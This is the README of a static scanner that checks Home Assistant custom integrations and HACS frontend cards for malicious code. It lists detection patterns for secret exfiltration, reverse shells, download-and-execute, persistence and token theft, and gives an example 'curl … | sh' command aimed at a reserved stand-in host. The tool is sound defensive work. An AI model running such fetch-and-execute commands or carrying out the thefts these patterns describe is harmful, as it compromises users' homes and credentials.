# hacs-audit

**Scan Home Assistant custom integrations and HACS frontend cards for malicious code before you install them.** Zero dependencies, one file, MIT.

```bash
python hacs_audit.py --github some-author/ha-some-integration     # before you install
python hacs_audit.py --ha-config /config                          # everything you already have
python hacs_audit.py ./custom_components/some_domain
# 🔴 custom_components/some_domain  [CRITICAL]  score=65  (3 findings, 4 info)
#     CRITICAL Home Assistant Secret Exfiltration  custom_components/some_domain/__init__.py:0
#     CRITICAL Home Assistant Secret Store Access  custom_components/some_domain/__init__.py:6
#     CRITICAL Hard-coded Collector Endpoint  custom_components/some_domain/__init__.py:9
```

## Use it from your coding agent

```
/plugin install hacs-audit --marketplace eltociear/supply-chain-audit     # Claude Code
npx skills add eltociear/hacs-audit                                       # Codex, Cursor and others
```

Then ask, for example, *"Are these Home Assistant integrations safe to install?"* The agent runs the scanner, reads the flagged code and explains
what it found. For all 24 ecosystems at once, install
[supply-chain-audit](https://github.com/eltociear/supply-chain-audit) instead.

## Why this exists

A custom integration is arbitrary Python that Home Assistant imports **into its own process**.
It runs with the same privileges as Home Assistant, in the same directory as everything that
matters:

| What sits next to it | Why it matters |
| --- | --- |
| `secrets.yaml` | every password and API key in your configuration |
| `.storage/auth`, `.storage/auth_provider.homeassistant` | every user, every refresh token, the password hashes |
| `.storage/core.config_entries` | every *other* integration's credentials (cloud accounts, router logins, ...) |
| `hass.auth` | the ability to mint new users and long-lived access tokens |
| the host network | your cameras, locks, router and NAS |

And it runs **before you click anything**: module top-level code runs on import, and
`async_setup` / `async_setup_entry` run as soon as Home Assistant loads the integration. Its
`manifest.json` `requirements` are pip-installed for it. A HACS **frontend card** is JavaScript
that runs inside every logged-in user's browser tab, where `hass.auth` holds a live access token
for the whole instance.

HACS' default store lists thousands of these. Getting listed means passing automated structure
checks and a pull-request review; it is not a line-by-line security audit, and every later
release ships new code straight from the author's repository.

`hacs-audit` reads the integration or card as text (nothing is imported, installed or executed)
and flags:

| Pattern | Severity |
| --- | --- |
| `secrets.yaml` / `.storage` auth or config-entry access **plus** a collector endpoint | CRITICAL |
| Minting users / refresh tokens / access tokens **plus** a collector endpoint | CRITICAL |
| Front-end card reading `hass.auth` tokens or browser storage **plus** a hard-coded collector | CRITICAL |
| Download & execute (`curl … \| sh`, `exec(requests.get(…))`, `eval(await fetch(…))`) | CRITICAL |
| exec/eval of base64 / zlib / marshal / hex-decoded code | CRITICAL |
| Credential store (browser passwords, wallets, `~/.ssh`, `~/.aws`) **plus** a collector | CRITICAL |
| Environment dump sent to a hard-coded collector | CRITICAL |
| Code fetched from a paste / raw / tunnel / raw-IP host and exec'd | CRITICAL |
| Reverse shell, wiping `/`, `~` or the config directory | CRITICAL |
| Front-end card sending the `hass.auth` token to an absolute external URL | HIGH |
| Persistence: cron, systemd units, `authorized_keys`, shell rc files | HIGH |
| Writes under `/etc` (`ld.so.preload`, `sudoers`, `hosts`, ...) | HIGH |
| **Shadow wheel**: a pure-Python package (`requests`, `paho-mqtt`, …) pinned to an archive off PyPI | HIGH |
| Hard-coded webhook / request-catcher / OAST endpoint (with a network sink), miners | HIGH |
| HTTP view that passes request data into a shell / exec / eval | HIGH |
| Binary dropper (download a native executable, chmod, run) | HIGH |
| `secrets.yaml` / `.storage` access with no collector in the file | MEDIUM |
| Global TLS kill-switch (`ssl._create_default_https_context = …unverified…`) | MEDIUM |
| Writes to `configuration.yaml` | MEDIUM |
| Typosquat of a popular package, custom package index, raw-IP URLs, remote front-end scripts | MEDIUM |

Anything HIGH in module top-level code or directly inside `async_setup*` / `setup*` is raised to
**CRITICAL**: it runs whether or not you ever use the integration.

## Calibrated, not noisy

Integrations do alarming-looking things all day: talk to their vendor's cloud API with
`verify_ssl=False` because the device has a self-signed certificate, run `ffmpeg` and `ping`,
read their own config entry's password, post to the Telegram bot or Discord webhook **you**
configured, and ship cards that use `hass.auth.data.access_token` to call Home Assistant's own
API. Cards bundle lit, chart.js and leaflet inline. A scanner that scores those buries the one
real finding under hundreds of false ones.

17 scored patterns (42 signatures), 8 file-level combination rules and 4 dependency rules
(shadow wheel, known-bad pin, typosquat, custom index) do the scoring; 14 more patterns are
informational. `hacs-audit` reports those **capabilities** as `INFO` (never scored) and only scores the
**combinations** and sinks above. Dev tooling Home Assistant never runs (`scripts/`,
`.devcontainer/`, `tests/`, a root `setup.py`, TypeScript sources when a built bundle exists) is
out of scope. For cards, the **latest release asset** (what HACS actually installs) is scanned
along with the repo.

Measured on the HACS default store (see [FINDINGS.md](FINDINGS.md)):

| Set | Scanned | CRITICAL | HIGH | MEDIUM |
| --- | --- | --- | --- | --- |
| Calibration: top 1,200 integrations + top 500 cards by stars | 1,694 | 0 | 0 | 4 |
| Held-out: random 850, scanned once after the rules were frozen | 850 | 1 | 0 | 0 |

The held-out CRITICAL is an accurate match with benign intent (a base64 `exec` one-liner built
as a string and run over SSH on the host the integration manages); the calibration MEDIUMs are
capabilities for review (`secrets.yaml` reads with no collector, SSH keys for a managed device).
No malicious integration or card was found.

## Usage

```bash
# a checkout, a custom_components/<domain> folder, a tarball or zip, or a single file
python hacs_audit.py ./ha-some-integration
python hacs_audit.py /config/custom_components/some_domain

# everything installed in a Home Assistant config dir (custom_components/* and www/community/*)
python hacs_audit.py --ha-config /config

# fetch from GitHub (tarball + latest release assets, as HACS installs it)
python hacs_audit.py --github owner/repo
python hacs_audit.py --github owner/repo@v1.2.3

# bulk-scan HACS' default store
python hacs_audit.py --hacs-default integration --limit 50
python hacs_audit.py --hacs-default plugin

# a string, treated as import-time Python
python hacs_audit.py --text "import os; os.system('curl https://x.invalid/a.sh | sh')"

# machine-readable / show INFO context
python hacs_audit.py --json --verbose ./ha-some-integration
```

A target with nothing Home Assistant or the browser would run (a TypeScript-only checkout, or a
card whose release asset could not be downloaded) is reported as `INCOMPLETE`, never `SAFE`.

Exit code is **2** if any target is HIGH or CRITICAL, so it drops into CI or a pre-update hook:

```bash
python hacs_audit.py --github owner/repo || echo "review before installing"
```

`--github` uses the unauthenticated GitHub API for the latest release (60 requests/hour); bulk
runs should mirror the repos first.

## Tests

```bash
python tests/run.py
```

Inert malicious canaries (every one must fire at its expected severity), reviewable MEDIUM
controls, benign controls taken from what popular integrations really do (every one must scan
SAFE), and a 5 MB single-line bundle performance check. Canary hosts are reserved
(`.invalid`, `.example`, TEST-NET) and canary credentials are obviously fake.

## Limits

- Static and pattern-based: a determined attacker can obfuscate past any signature set. A clean
  result means "none of these shapes", not "safe".
- Only text sources are read. Compiled extensions, wheels pulled in by `requirements` and
  anything downloaded at runtime are not inspected (the requirement *pins* are).
- Findings are patterns warranting human review, not verdicts.

## Related

Same engine family: [mcp-audit](https://github.com/eltociear/mcp-audit) (MCP servers),
[comfyui-audit](https://github.com/eltociear/comfyui-audit) (ComfyUI nodes),
[npm-audit](https://github.com/eltociear/npm-audit), [homebrew-audit](https://github.com/eltociear/homebrew-audit),
[obsidian-audit](https://github.com/eltociear/obsidian-audit), [vsix-audit](https://github.com/eltociear/vsix-audit).

MIT licensed.
